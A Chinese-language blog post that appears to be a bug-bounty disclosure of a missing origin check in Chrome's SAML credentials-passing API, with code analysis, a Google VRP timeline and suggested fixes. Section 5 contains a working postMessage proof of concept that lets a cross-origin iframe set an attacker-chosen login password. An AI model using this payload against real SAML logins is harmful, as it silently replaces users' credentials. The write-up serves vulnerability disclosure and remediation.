---
title: Chrome SAML 凭证传递 API 的信任边界缺口：IdP 页面里的任意跨源 iframe 改写用户的登录密码
date: 2026-11-06 20:30:00
categories:
  - cyber
tags:
  - SRC
---

## 摘要

Chrome 的企业 SAML 登录流程里有一个"凭证传递 API"（credentials passing API）。它的设计用途是让 SAML IdP 的页面把用户刚刚输入的密码交给 Chrome，并且只允许 IdP 页面调用。但承载这类调用的消息通道在凭证路径上没有做任何 origin 校验，结果是：IdP 登录页里嵌入的**任意跨源 iframe**，包括统计脚本、广告、客服挂件，或者任何被入侵的第三方内容，都能调用这个 API，把攻击者选定的值设成用户的登录密码。API 一旦被调用，用户真实输入的密码就会被丢弃。

我在 Chrome 156.0.8078.80（stable，Windows）上动态验证了完整链路，并在 2026-11-06 提交给 Google VRP。Google 在自动回执发出 11 分钟后写明已在 Linux 上复现成功，覆盖 extended（M148）、stable（M156）、beta（M158）、latest（M159）四个渠道，随后有工程师留言，因严重级别为 S0/S1 而设置了修复里程碑。报告的最终状态是 **Duplicate**（重复报告），报告页面上没有奖金记录。

## 1. 背景：这个 API 为什么存在

企业用户通过 SAML 单点登录进入 Chrome 或 ChromeOS 时，身份验证发生在公司的 IdP 页面上。验证成功后，Chrome 拿到的是 SAML 断言，而不是用户的密码。但 ChromeOS 需要密码来加密用户数据并支持离线登录，所以 Chrome 提供了一个 API，让 IdP 页面在验证完用户之后主动把密码传给 Chrome。`saml_injected.js` 文件头的注释写得很清楚：

```js
/**
 * @fileoverview
 * Script to be injected into SAML provider pages, serving three main purposes:
 * 1. Signal hosting extension that an external page is loaded so that the
 *    UI around it should be changed accordingly;
 * 2. Provide an API via which the SAML provider can pass user credentials to
 *    Chrome OS, allowing the password to be used for encrypting user data and
 *    offline login.
 * 3. Scrape password fields, making the password available to Chrome OS even if
 *    the SAML provider does not support the credential passing API.
 */
```

API 本身很简单。IdP 页面向自己的 `window` 发送 `postMessage`，消息类型是 `gaia_saml_api`，调用方法有三种：

- `initialize`：协商 API 版本（当前只有版本 1）。
- `add`：带一个 token 存入密码，`keyType` 只接受 `KEY_TYPE_PASSWORD_PLAIN`。
- `confirm`：用同一个 token 确认。被确认的 token 对应的密码才会被采用；如果没有确认过，就取最后一次 `add` 的值。

相关代码都在 `chrome/browser/resources/gaia_auth_host/` 目录下。同一套认证宿主既用于 ChromeOS 的开箱设置（`chrome://oobe`），也用于桌面端的 `chrome://chrome-signin`、`chrome://password-change` 和 `chrome://lock-reauth`。

## 2. 消息是怎么从 IdP 页面到达特权页的

认证页面加载在一个 `<webview>` 里，宿主是特权 WebUI 页面。Chrome 往 webview 里的每个 http/https 页面注入一份脚本 `saml_injected.js`，由它接收 API 调用并层层转发到宿主页面：

```
[特权页 chrome://chrome-signin]      SamlHandler.onAPICall_    处理 initialize / add / confirm
        ▲  PostMessageChannel.runAsDaemon()
[webview 顶层 frame：IdP 登录页]      APICallForwarder          注入脚本，向上转发
        ▲  postMessage(parent)
[嵌套的跨源 iframe：第三方内容]       APICallForwarder          同一份注入脚本
        window.postMessage({type:'gaia_saml_api', call:{…}}, '*')
```

这个设计有一个前提：只有 IdP 自己的页面会发起调用。问题在于，代码里没有任何一处去验证这个前提。

## 3. 根因：四道应该有而没有的检查

以下行号取自 2026-11-05 的 Chromium `main` 快照。

### 3.1 注入脚本运行在每一个 frame 里

`saml_handler.js:387-394`：

```js
this.webview_.addContentScripts([{
  name: injectedScriptName,
  matches: ['http://*/*', 'https://*/*'],
  js: {files: [injectedJs]},
  all_frames: true,
  run_at: 'document_start',
}]);

PostMessageChannel.runAsDaemon(this.onConnected_.bind(this));
```

`matches` 匹配所有 http/https 地址，`all_frames` 为 `true`。SAML 流程会在多个 IdP 页面之间跳转，所以这样写有其必要，但它同时让每一个子 frame，包括跨源 iframe，都拿到了一份 API 转发器。

### 3.2 每个 frame 的入口只检查"消息是不是发给我的"

`saml_injected.js:46-54`：

```js
onMessage_(event) {
  if (event.source !== window || typeof event.data !== 'object' ||
      !event.data.hasOwnProperty('type') ||
      event.data.type !== 'gaia_saml_api') {
    return;
  }
  // Forward API calls to the background script.
  this.channel_.send({name: 'apiCall', call: event.data.call});
},
```

这里只有两个条件：`event.source === window` 和消息类型。前者只能证明消息是发到**当前 frame 自己的窗口**的，任何在这个 frame 里运行的脚本都满足，包括跨源 iframe 自己的页面脚本。`event.origin` 从头到尾没有被检查。

同一个文件里的滚动阴影功能倒是做了区分，它只在顶层 frame 里启用（`saml_injected.js:218-221`）：

```js
// Send scroll information from the topmost frame.
if (window.top === window.self) {
```

### 3.3 中继链无条件向上转发

各 frame 之间用 `PostMessageChannel` 组成一条中继链，把消息逐级传给顶层 frame，再交给宿主页面。`post_message_channel.js:273-283`：

```js
if (e.data.type === PORT_MESSAGE) {
  // Dispatch port message to ports if this is the daemon page or
  // the message is from upperWindow. In case of null upperWindow,
  // the message is assumed to be forwarded to upperWindow and queued.
  if (this.isDaemon ||
      (this.upperWindow && e.source === this.upperWindow)) {
    this.dispatchMessageToPort_(e);
  } else {
    this.postToUpperWindow(e.data);
  }
}
```

一个非顶层的 frame 只要收到的消息不是来自自己的父窗口，就走 `else` 分支原样转发给父窗口，不看来源。每个子 frame 向上发送时使用的目标 origin 也是通配符（`post_message_channel.js:129-130`）：

```js
this.upperWindow = isTopLevelWindow() ? null : window.parent;
this.upperOrigin = isTopLevelWindow() ? '' : '*';
```

整个文件里唯一的 origin 白名单只用于 `CHANNEL_INIT` 握手（`post_message_channel.js:294-297`）：

```js
} else if (e.data.type === CHANNEL_INIT_MESSAGE) {
  if (ALLOWED_ORIGINS.indexOf(e.origin) === -1) {
    return;
  }
```

`ALLOWED_ORIGINS` 列出的是 `chrome://oobe`、`chrome://chrome-signin`、`chrome://password-change`、`chrome://lock-reauth`。它约束的是**哪些特权页面可以托管这个 webview**，而不是 webview 里的哪些 frame 可以发送 API 调用。

### 3.4 特权端的处理函数不看来源

消息最终到达 `SamlHandler.onAPICall_`（`saml_handler.js:941-1002`）。`add` 分支是这样的（959-971 行）：

```js
if (call.method === 'add') {
  if (API_KEY_TYPES.indexOf(call.keyType) === -1) {
    console.warn('SamlHandler.onAPICall_: unsupported key type');
    this.recordInAPIErrorHistogram_(
        SamlHandler.ApiErrorType.UNSUPPORTED_KEY);
    return;
  }
  // Not setting |email_| and |gaiaId_| because this API call will
  // eventually be followed by onCompleteLogin_() which does set it.
  this.apiTokenStore_[call.token] = call;
  this.lastApiPasswordBytes_ = call.passwordBytes;
  console.info('SamlHandler.onAPICall_: password added');
  this.dispatchEvent(new CustomEvent('apiPasswordAdded'));
}
```

整个函数里没有 origin、没有 frame 身份、没有"这是不是 IdP 自己的页面"的判断。`add` 不要求先调用过 `initialize`；`confirm` 只检查 token 是否存在于 `apiTokenStore_` 里，而这个 token 正是调用者自己刚刚通过 `add` 放进去的。

特权端唯一一处与 frame 相关的检查在 `onConnected_`（`saml_handler.js:869-872`）：

```js
onConnected_(port) {
  if (port.targetWindow !== this.webview_.contentWindow) {
    return;
  }
```

它检查的是通道另一端的窗口是不是 webview 的顶层窗口。但所有子 frame 的连接都会被中继到顶层 frame 再到达宿主，所以这个检查验证的永远是**最后一跳**，而不是最初的发起者。无论是 IdP 顶层页面发起的调用，还是嵌套很深的跨源 iframe 发起的调用，它都同样通过。

作为对照，处理普通 Gaia 消息的路径是有 origin 校验的。`authenticator.js:1074-1081`：

```js
isGaiaMessage_(e) {
  if (!this.isWebviewEvent_(e)) {
    return false;
  }

  // The event origin does not have a trailing slash, while `idpOrigin_` does.
  // Strip the trailing slash from `idpOrigin_` before comparison.
  if (e.origin !== this.idpOrigin_.substring(0, this.idpOrigin_.length - 1)) {
    return false;
```

也就是说，代码库在同类路径上有现成的正确写法，唯独传递原始密码的这一条路径没有。

## 4. 攻击者的值如何成为登录密码

`authenticator.js:1179-1188`：

```js
if (this.samlHandler_.samlApiUsed) {
  if (this.samlApiUsedCallback) {
    // Makes distinction between Gaia and Chrome Credentials Passing API
    // login to properly fill ChromeOS.SAML.ApiLogin metrics.
    this.samlApiUsedCallback(this.authFlow === AuthFlow.SAML);
  }
  this.password_ = this.samlHandler_.apiPasswordBytes;
  this.onAuthCompleted_();
  return;
}
```

只要有过一次 `add`，`samlApiUsed` 就为真，登录密码便**完全**取自这个 API。而用户真实输入的密码，也就是注入脚本从密码框里抓取到的那个值，只有在 API **没有**被使用时才会被带上（`authenticator.js:1271-1274`）：

```js
let scrapedPasswords = [];
if (this.authFlow === AuthFlow.SAML && !this.samlHandler_.samlApiUsed) {
  scrapedPasswords = this.samlHandler_.scrapedPasswords;
}
```

所以攻击者的一次 `add` 同时做了两件事：装入自己的值，以及关掉本可以携带真实密码的那条备用通道。存储还是后写覆盖先写，如果攻击者的 `add` 晚于 IdP 自己的 `add`，合法的值也会被覆盖。

在桌面端，这个密码随后经 `chrome.send('completeLogin', [credentials])` 进入 C++（`inline_login_handler.cc:192`），再传到 `FinishCompleteLogin` 和 `InlineSigninHelper`（`inline_login_handler_impl.cc:322-324, 160`）。在 Windows 凭据提供程序（GCPW）的流程里，它被放进回传给凭据提供程序的字典（`inline_login_handler_impl.cc:201`）：

```cpp
args.Set(credential_provider::kKeyPassword, base::Value(password_));
```

## 5. PoC

在攻击者的 iframe 里执行，时机是用户停留在 IdP 页面、尚未完成登录期间：

```js
window.postMessage({
  type: 'gaia_saml_api',
  call: {method: 'initialize', requestedVersion: 1}
}, '*');

window.postMessage({
  type: 'gaia_saml_api',
  call: {
    method: 'add',
    keyType: 'KEY_TYPE_PASSWORD_PLAIN',
    token: 'attacker-token',
    passwordBytes: 'attacker-chosen-value'
  }
}, '*');

window.postMessage({
  type: 'gaia_saml_api',
  call: {method: 'confirm', token: 'attacker-token'}
}, '*');
```

三条消息都是发给 iframe 自己的 `window`，所以 `event.source === window` 成立。消息经中继链逐级上传，到达特权页的 `onAPICall_`，整个过程没有任何一跳检查来源。

## 6. 验证

### 6.1 本地动态验证

验证环境是 Google Chrome 156.0.8078.80（stable），Windows 10 x64，不需要自己编译 Chromium。本地搭了两个 HTTP 服务：`127.0.0.1:8080` 伪装 GAIA，把请求重定向到一个带 `google-accounts-saml: start` 响应头的伪 IdP 页面；`127.0.0.1:8081` 提供跨源的攻击者 iframe（端口不同，所以是不同的 origin）。启动 Chrome 时用官方测试开关 `--gaia-config` 把 GAIA 地址指向本地服务，再打开 `chrome://chrome-signin/?reason=6`。

观察到的事实：

1. webview 加载了伪 IdP 页面，跨源攻击者 iframe 在认证 webview 内成功渲染。
2. 攻击者 iframe 收到了特权端的 API 回包，这种回包只能由 `SamlHandler` 产生：

   ```
   {"result":"initialized","version":1,"keyTypes":["KEY_TYPE_PASSWORD_PLAIN"]}
   ```

3. 特权页的 console 显示三条调用被完整处理：

   ```
   SamlHandler.onAPICall_: call.method = initialize
   SamlHandler.onAPICall_ is initialized successfully
   SamlHandler.onAPICall_: call.method = add
   SamlHandler.onAPICall_: password added
   SamlHandler.onAPICall_: call.method = confirm
   SamlHandler.onAPICall_: password confirmed
   ```

4. 走完登录流程后，特权页发给 C++ 的 `completeLogin` 载荷里，密码是攻击者的值，抓取到的真实密码列表为空：

   ```
   chrome.send('completeLogin', [{
     "email": "victim@example.com",
     "gaiaId": "123456789",
     "password": "poc-attacker-controlled-value",
     "usingSAML": true,
     "scrapedSAMLPasswords": [],
     ...
   }])
   ```

5. 浏览器进程用登录流程里的授权码换取了 token，随后回传给 Windows 凭据提供程序的字典里，密码字段同样是攻击者的值：

   ```
   chrome.send('lstFetchResults', [{
     "password": "poc-attacker-controlled-value",
     "email": "victim@example.com",
     "id": "123456789",
     "access_token": "poc-access-token",
     "refresh_token": "poc-refresh-token"
   }])
   ```

有一个复现细节值得记下：Chrome 156 会把命令行里传入的 `chrome://` 地址替换成新标签页，所以 `chrome://chrome-signin/?reason=6` 要在已经运行的浏览器会话里打开。

### 6.2 Google 的复现

报告提交后，Google 在评论中写明"Successfully reproduced on Linux."，并列出了复现结果：

| 渠道 | 版本 | 结果 |
|---|---|---|
| extended | M148 | Reproduced |
| stable | M156 | Reproduced |
| beta | M158 | Reproduced |
| latest | M159 | Reproduced |

也就是说，在提交的这个时间点，从 M148 到 M159 的所有渠道都受影响。

## 7. 影响

- **攻击者选定的值成为登录凭证。** 在 Windows 的 GCPW 流程里，这个值随合法 token 一起到达凭据提供程序的交接点，这一点已经动态观察到。真正的 GCPW 登录会话里的最终消费者在测试环境中并不存在，所以没有执行到那一步。
- **ChromeOS 上的后果是推断。** 按这个 API 自身文档的描述，密码用于加密用户数据和离线登录。如果被替换的值走到了这一步，用户离线登录时输入真实密码将无法通过，而攻击者知道这个离线口令。这部分我没有在 ChromeOS 设备上验证，依据的是 API 的设计用途。
- **真实密码被抑制。** 用户没有任何可见的反馈能察觉异常。
- **前提条件很少。** 企业 SAML 登录，加上 IdP 页面里有任意一个第三方跨源 iframe。不需要额外的用户交互，也不需要其他漏洞。普通网页无法直接触发这个问题，攻击者必须先进入 IdP 页面。

## 8. 提交与结果

报告于 2026-11-06 提交到 Google VRP，分类为 Chrome。以下是报告页面上的时间线，均为 2026-11-06：

| 时间 | 事件 |
|---|---|
| 02:33 | 自动回执，确认收到报告 |
| 02:44 | Google 评论："Successfully reproduced on Linux."，列出四个渠道的复现结果和复现配方 |
| 02:46 | Sheepdog 自动分派，附 `reprobot.log` |
| 02:47 | 状态更新为 TRIAGED |
| 15:52 | Google 工程师评论："Setting milestone because of s0/s1 severity." |
| 21:14 | 状态更新为 DUPLICATE |

最终状态是 **Duplicate**。按字面含义，这个问题在此之前已经被其他人报告，或者已经在 Google 内部被追踪；页面没有说明重复的是哪一条。报告页面上没有奖金记录。

页面上还有一段自动生成的"Report Analysis"，结论是"Out of Scope: The report is out of scope for the selected VRP."，并注明这段反馈不属于用户提交的内容。它与人工分派的结论并不一致：自动分析认为超出范围，而工程师按照 S0/S1 的严重级别设置了修复里程碑。

我没有再追问重复的具体原因。从提交到关闭的整个过程不到 19 个小时，问题本身得到了确认，但发现者的位置不属于这份报告。

## 9. 修复建议

以下三种改法任意一种都足以堵住这个问题：

1. **只在 IdP 自己的 frame 里安装转发器。** 在 `saml_injected.js` 中，用 `window.top === window.self` 包住 `apiCallForwarder.init(channel)`，和同文件里滚动阴影功能的做法一致。如果同源子 frame 也需要使用 API，可以把条件放宽为"与顶层 frame 同源"。
2. **约束中继链。** 中间 frame 只向上转发那些发起 frame 的 origin 与顶层 frame 的 origin 一致的 `apiCall`、`updatePassword` 和 `CHANNEL_CONNECT` 消息。
3. **在特权端校验。** 让 `saml_handler.js` 验证 API 通道的 origin 等于 IdP 的 origin，参照 `isGaiaMessage_` 的写法。

另外可以顺带加固一点：要求 `add` 和 `confirm` 必须在 `initialize` 之后才生效。

## 10. 复盘

1. **"IdP 页面可信"不等于"IdP 页面里的所有 frame 都可信"。** 跨源 iframe 是另一个主体，这是 Web 安全模型最基本的一条边界。把对页面的信任延伸到页面里嵌入的任意第三方内容，就是这个漏洞的本质。
2. **`event.source === window` 是 frame 身份检查，不是 origin 检查。** 它只能说明消息来自当前 frame，而当前 frame 里运行的可能是任何人。
3. **经过中继之后，消费端的校验只能覆盖最后一跳。** `onConnected_` 里的窗口检查并没有错，它只是回答不了"最初的发起者是谁"。只要架构里有转发，发起者的身份就必须在转发环节被约束，或者被原样传递下去。
4. **以 `all_frames: true` 注入的特权脚本需要 frame 门控。** 同一个文件里已经给不敏感的功能加了顶层 frame 的限制，传递密码的 API 反而没有。
5. **在消费者端看来"已经被补偿"的缺失校验，值得再往上游追一层。** 最初发现的疑点是中继链在宿主一侧不检查来源，但这个缺口实际上被消费端的检查抵消了。真正的洞在下一层：子 frame 的转发路径。
6. **被标记为"已饱和"的攻击面也可能有漏洞。** `saml_injected.js` 的版权头是 2013 年，这段代码已经存在了十多年。
7. **先到先得。** 这次的问题是别人先报了。复现做得再完整，也改变不了 Duplicate 的结果。发现之后尽快提交，比把报告打磨到完美更重要。

## 附：引用说明

- 文中的源码行号来自 2026-11-05 的 Chromium `main` 快照，涉及文件均位于 `chrome/browser/resources/gaia_auth_host/`，以及 `chrome/browser/ui/webui/signin/`。
- 本地动态验证的输出摘自验证当天（2026-11-06）的记录。
- Google 侧的时间线和评论内容摘自 bughunters.google.com 上的报告页面。
